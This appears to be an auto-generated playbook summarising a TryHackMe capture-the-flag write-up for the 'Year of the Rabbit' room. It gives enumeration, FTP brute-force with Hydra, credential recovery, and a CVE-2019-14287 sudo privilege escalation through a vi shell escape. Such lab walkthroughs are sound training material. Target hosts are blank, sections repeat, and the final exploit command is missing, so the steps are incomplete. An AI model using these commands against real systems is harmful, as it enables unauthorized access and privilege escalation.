# Year of the Rabbit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0EA63AF43E14D2C5`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/year-of-the-rabbit.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/year-of-the-rabbit.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Time to enter the warren...* A rabbit-themed easy box that chains web enumeration, FTP brute-force, Brainfuck decoding, lateral movement between users, and a classic sudo misconfiguration exploit. Objectives: Obtain user.txt (Task 1) Obtain root.txt (Task 1)

## Concept

Time to enter the warren...* A rabbit-themed easy box that chains web enumeration, FTP brute-force, Brainfuck decoding, lateral movement between users, and a classic sudo misconfiguration exploit. Objectives: Obtain user.txt (Task 1) Obtain root.txt (Task 1)

## Objective

Reproduce the documented solution for Year of the Rabbit and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap
- Web — Gobuster
- /assets/` — CSS comment leak
- Steganography — `strings` on the PNG

## Tools

nmap, gobuster, dirb, burpsuite, curl, wget, strings, file, hydra, dcode

## Phases

### analysis: Nmap

Typical results: Anonymous FTP login is denied — credentials must be discovered elsewhere. HTTP is the logical starting point for the warren.

```bash
nmap -sC -sV
```

### analysis: Web — Gobuster

Directory brute-force on the web root: Notable finding: /assets/

```bash
gobuster dir -u http:/// -w /usr/share/wordlists/dirb/common.txt
```

### analysis: `/assets/` — CSS comment leak

Inside style.css, an HTML comment points to a hidden PHP page:

```bash
/sup3r_s3cr3t_fl4g.php
```

### analysis: Steganography — `strings` on the PNG

Download the image: Near the end of the output: an FTP username (ftpuser) and a long list of candidate passwords embedded in the file. Save only the password candidates to a wordlist file for Hydra.

```bash
wget http:////Hot_Babe.png
strings Hot_Babe.png
```

**Expected:** output: an FTP username (ftpuser) and a long list of candidate passwords embedded in the file.

### exploitation: FTP brute-force

Hydra tests the extracted credentials against vsFTPd: Successful login grants FTP access.

```bash
hydra -l ftpuser -P ftp_passwords.txt ftp:// -t 4
```

### analysis: FTP — Brainfuck credentials

List and download the file on the server: The file contents are Brainfuck — an esoteric programming language. Decode with an online interpreter (e.g. dcode.fr Brainfuck) to recover SSH credentials for user eli.

```bash
ftp ftpuser@
ls
get Eli\'s_Creds.txt
```

### exploitation: Initial shell — SSH as eli

On login, a message from root to Gwendoline mentions a *"leet s3cr3t hiding place"*.

```bash
ssh eli@
```

### analysis: Locate Gwendoline's password

Search for the secret path: Hidden file (example path): Read it — root left Gwendoline's password in plaintext. Switch user: Submit on TryHackMe.

```bash
locate s3cr3t
```

### analysis: Locate Gwendoline's password (command 2)

Search for the secret path: Hidden file (example path): Read it — root left Gwendoline's password in plaintext. Switch user: Submit on TryHackMe.

```bash
/usr/games/s3cr3t/.th1s_m3ss4g3_15_f0r_gw3nd0l1n3_0nly!
```

### analysis: Locate Gwendoline's password (command 3)

Search for the secret path: Hidden file (example path): Read it — root left Gwendoline's password in plaintext. Switch user: Submit on TryHackMe.

```bash
su gwendoline
cat /home/gwendoline/user.txt
```

### privilege_escalation: Privilege escalation — CVE-2019-14287 (sudo)

Check sudo permissions: Typical output: Gwendoline can run vi as any user except root — but sudo 1.8.28 and below (here: 1.8.10p3) mishandles user ID -1, treating it as 0 (root). Verify version: Exploit: Inside vi, spawn a root shell: Confirm: Reference: CVE-2019-14287 | GTFOBins — vi

```bash
sudo -l
```

**Expected:** User gwendoline may run the following commands:
    (ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt
...
:!/bin/bash

### privilege_escalation: Privilege escalation — CVE-2019-14287 (sudo) (command 2)

Check sudo permissions: Typical output: Gwendoline can run vi as any user except root — but sudo 1.8.28 and below (here: 1.8.10p3) mishandles user ID -1, treating it as 0 (root). Verify version: Exploit: Inside vi, spawn a root shell: Confirm: Reference: CVE-2019-14287 | GTFOBins — vi

```bash
sudo -V
```

**Expected:** User gwendoline may run the following commands:
    (ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt
...
:!/bin/bash

## Failed Approaches / Negative Results

- Browsing /sup3r_s3cr3t_fl4g.php triggers a JavaScript alert, then redirects to a Rick Astley video. This is intentional misdirection. Bypass options: With Burp or JS disabled, the true directory appears (e.g. /WExYY2Cv-qU/). It contains a single image: Hot_Babe.png.

## Lessons Learned

- A well-designed beginner room that teaches not to follow the obvious rabbit hole — literally.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/year-of-the-rabbit.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/year-of-the-rabbit.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
